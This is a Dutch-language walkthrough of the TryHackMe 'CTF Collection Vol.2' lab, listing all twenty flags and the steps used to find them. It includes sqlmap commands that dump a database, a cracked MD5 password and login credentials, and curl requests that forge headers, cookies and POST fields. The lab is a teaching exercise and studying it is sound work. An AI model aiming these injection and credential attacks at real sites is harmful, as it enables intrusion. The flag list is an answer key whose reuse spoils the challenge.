# TryHackMe - CTF Collection Vol.2 Write-up

**Auteur:** Jouw Naam  
**Datum:** 2024  
**Platform:** TryHackMe  
**Moeilijkheid:** Medium  
**Alle Easter Eggs gevonden:** 20/20

---

## Samenvatting

CTF Collection Vol.2 is een TryHackMe machine gemaakt door DesKel. De machine bevat 20 Easter Eggs die gevonden worden via verschillende technieken zoals web enumeration, SQL injection, cookie manipulatie, header manipulation en encoding/decoding.

---

## Tools Gebruikt

| Tool | Doel |
|------|------|
| Nmap | Netwerk scanning |
| Nikto | Web vulnerability scanning |
| Gobuster | Directory enumeration |
| Burp Suite | HTTP request manipulatie |
| SQLmap | SQL injection automatisering |
| curl | HTTP requests |
| John the Ripper | Hash cracking |

---

## Easter Eggs Overzicht

| Egg | Techniek | Flag |
|-----|----------|------|
| 1 | Hex decode + Base64 decode | THM{4u70b07_r0ll_0u7} |
| 2 | Source code analyse | THM{f4ll3n_b453} |
| 3 | SQL injection via SQLmap | THM{y0u_c4n'7_533_m3} |
| 4 | SQL injection database dump | THM{1nj3c7_l1k3_4_b055} |
| 5 | Hash cracking MD5 | THM{wh47_d1d_17_c057_70_cr4ck_7h3_5ql} |
| 6 | Nikto header analyse | THM{l37'5_p4r7y_h4rd} |
| 7 | Cookie manipulatie | THM{w3lc0m3!_4nd_w3lc0m3} |
| 8 | User-Agent manipulatie | THM{h3y_r1ch3r_wh3r3_15_my_k1dn3y} |
| 9 | HTML broncode analyse | THM{60nn4_60_f457} |
| 10 | Referer header manipulatie | THM{50rry_dud3} |
| 11 | POST parameter manipulatie | THM{366y_b4k3y} |
| 12 | JavaScript hex decode | THM{h1dd3n_j5_f1l3} |
| 13 | Redirect analyse | THM{1_c4n'7_b3l13v3_17} |
| 14 | Base64 image decode | THM{d1r3c7_3mb3d} |
| 15 | Combinatie puzzel | THM{ju57_4_64m3} |
| 16 | HTML tampering via curl | THM{73mp3r_7h3_h7ml} |
| 17 | Binary decode chain | THM{j5_j5_k3p_d3c0d3} |
| 18 | Custom HTTP header | THM{70ny_r0ll_7h3_366} |
| 19 | Kleine afbeelding analyse | THM{700_5m4ll_3yy} |
| 20 | POST credentials | THM{17_w45_m3_4ll_4l0n6} |

---

## Gedetailleerde Oplossingen

### Easter Egg 1 - Hex + Base64 Decode
```
robots.txt bevatte hex string:
45 61 73 74 65 72 20 31 3a...

Stap 1: Hex naar tekst converteren
Stap 2: Base64 meerdere keren decoderen
Flag: THM{4u70b07_r0ll_0u7}
```

### Easter Egg 2 - Source Code
```
Broncode van /login pagina bekeken
Flag gevonden in HTML comments
Flag: THM{f4ll3n_b453}
```

### Easter Egg 3 & 4 - SQL Injection
```bash
sqlmap -u "http://IP/login" --dbs --batch
sqlmap -u "http://IP/login" -D THM_f0und_m3 --tables
sqlmap -u "http://IP/login" -D THM_f0und_m3 -T nothing_inside --dump

Flag 3: THM{y0u_c4n'7_533_m3}
Flag 4: THM{1nj3c7_l1k3_4_b055}
```

### Easter Egg 5 - Hash Cracking
```bash
# MD5 hash gevonden via SQLmap:
# 05f3672ba34409136aa71b8d00070d1b

# Gekraakt via online tool/John:
# Resultaat: cutie

# Ingelogd als DesKel
Flag: THM{wh47_d1d_17_c057_70_cr4ck_7h3_5ql}
```

### Easter Egg 6 - Nikto Scan
```bash
nikto -h 10.10.54.215

# Uncommon header gevonden:
# busted: Hey, you found me...
Flag: THM{l37'5_p4r7y_h4rd}
```

### Easter Egg 7 - Cookie Manipulatie
```
Burp Suite gebruikt om cookie te wijzigen:
Invited=0 → Invited=1

Flag: THM{w3lc0m3!_4nd_w3lc0m3}
```

### Easter Egg 8 - User-Agent
```
User-Agent gewijzigd naar iPhone via Burp Suite:
Mozilla/5.0 (iPhone; CPU iPhone OS 13_1_2...)

Flag: THM{h3y_r1ch3r_wh3r3_15_my_k1dn3y}
```

### Easter Egg 9 - HTML Broncode
```
GET /ready/ HTTP/1.1
Flag verborgen in HTML comment van snel
verdwijnende pagina

Flag: THM{60nn4_60_f457}
```

### Easter Egg 10 - Referer Header
```bash
curl -H "Referer: tryhackme.com" http://IP/free_sub/

Flag: THM{50rry_dud3}
```

### Easter Egg 11 - POST Parameter
```bash
curl -d "dinner=egg&submit=submit" -X POST http://IP/

# dinner=salad gewijzigd naar dinner=egg
Flag: THM{366y_b4k3y}
```

### Easter Egg 12 - JavaScript Hex
```javascript
// Hex string in JavaScript bestand gevonden:
// 4561737465722031322069732054484d...
// Geconverteerd naar tekst

Flag: THM{h1dd3n_j5_f1l3}
```

### Easter Egg 13 - Redirect
```
/ready/ redirect naar /gone.php gevolgd
Flag gevonden op gone.php

Flag: THM{1_c4n'7_b3l13v3_17}
```

### Easter Egg 14 - Base64 Image
```
Base64 encoded afbeelding gevonden
Gedecodeerd via codebeautify.org

Flag: THM{d1r3c7_3mb3d}
```

### Easter Egg 15 - Puzzel
```
Hash analyse: 51 89 77 93 126 14 93 10
Combinatie: GameOver

Flag: THM{ju57_4_64m3}
```

### Easter Egg 16 - HTML Tampering
```bash
curl -d "button1=button1&button2=button2&button3=button3" \
     -X POST http://IP/game2/

# Alle 3 knoppen tegelijk via curl
Flag: THM{73mp3r_7h3_h7ml}
```

### Easter Egg 17 - Binary Decode Chain
```
Binary → Decimal → Hex → Tekst

1000101...
→ Meerdere conversie stappen

Flag: THM{j5_j5_k3p_d3c0d3}
```

### Easter Egg 18 - Custom Header
```bash
curl -H "egg:Yes" http://IP/

Flag: THM{70ny_r0ll_7h3_366}
```

### Easter Egg 19 - Kleine Afbeelding
```
/small endpoint bezocht
Kleine afbeelding geanalyseerd

Flag: THM{700_5m4ll_3yy}
```

### Easter Egg 20 - POST Credentials
```bash
curl -d "username=DesKel&password=heIsDumb" \
     -X POST http://IP/

Flag: THM{17_w45_m3_4ll_4l0n6}
```

---

## Lessons Learned

1. Altijd `robots.txt` checken voor verborgen informatie
2. HTML broncode bekijken voor verborgen flags
3. HTTP headers kunnen aangepast worden voor extra toegang
4. Cookie waarden zijn manipuleerbaar via Burp Suite
5. SQL injection kan databases blootleggen
6. MD5 hashes zijn te kraken via wordlists
7. Nikto vindt verborgen headers en informatie
8. POST parameters kunnen aangepast worden via curl
9. JavaScript bestanden bevatten soms verborgen data
10. Encoding chains: Hex, Base64, Binary combineren

---

## Technieken Samenvatting

| Categorie | Technieken |
|-----------|------------|
| Web Recon | robots.txt, broncode, Nikto, Gobuster |
| SQL | SQLmap, database dump, hash cracking |
| HTTP Manipulatie | Burp Suite, curl, headers, cookies |
| Encoding | Hex, Base64, Binary, JavaScript |
| Authenticatie | Cookie, User-Agent, Referer, POST |

---

*Dit write-up is gemaakt voor educatieve doeleinden op TryHackMe platform.*
